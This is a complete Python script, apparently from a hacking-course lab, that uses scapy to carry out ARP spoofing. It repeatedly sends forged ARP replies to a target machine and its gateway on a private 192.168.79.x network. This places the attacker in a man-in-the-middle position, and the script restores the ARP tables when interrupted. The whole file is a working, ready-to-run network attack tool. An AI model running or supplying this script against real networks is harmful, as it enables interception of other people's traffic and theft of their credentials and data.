#!/usr/bin/env python

import scapy.all as scapy
import time


def get_mac(ip):
    arp_request = scapy.ARP(pdst=ip)
    broadcast = scapy.Ether(dst="ff:ff:ff:ff:ff:ff")
    arp_request_broadcast = broadcast / arp_request
    answered_list = scapy.srp(arp_request_broadcast, timeout=1, verbose=False)[0]

    if len(answered_list) == 0:
        print(f"[!] No response for IP: {ip}")
        return None
    return answered_list[0][1].hwsrc


def spoof(target_ip, spoof_ip):
    target_mac = get_mac(target_ip)
    if not target_mac:
        print(f"[!] Could not find MAC for {target_ip}")
        return

    packet = scapy.Ether(dst=target_mac) / scapy.ARP(
        op=2,
        pdst=target_ip,
        hwdst=target_mac,
        psrc=spoof_ip
    )
    scapy.sendp(packet, verbose=False)


def restore(destination_ip, source_ip):
    destination_mac = get_mac(destination_ip)
    source_mac = get_mac(source_ip)
    if not (destination_mac and source_mac):
        print("[!] Could not restore ARP table (missing MAC).")
        return

    packet = scapy.Ether(dst=destination_mac) / scapy.ARP(
        op=2,
        pdst=destination_ip,
        hwdst=destination_mac,
        psrc=source_ip,
        hwsrc=source_mac
    )
    scapy.sendp(packet, count=4, verbose=False)


target_ip = "192.168.79.130"
gateway_ip = "192.168.79.2"

try:
    sent_packets_count = 0
    while True:
        spoof(target_ip, gateway_ip)
        spoof(gateway_ip, target_ip)
        sent_packets_count += 2
        print("\r[+] Packets sent:", sent_packets_count, end="")
        time.sleep(2)

except KeyboardInterrupt:
    print("\n[+] Detected CTRL+C ..... Resetting ARP tables..... Please Wait.\n")
    restore(target_ip, gateway_ip)
    restore(gateway_ip, target_ip)
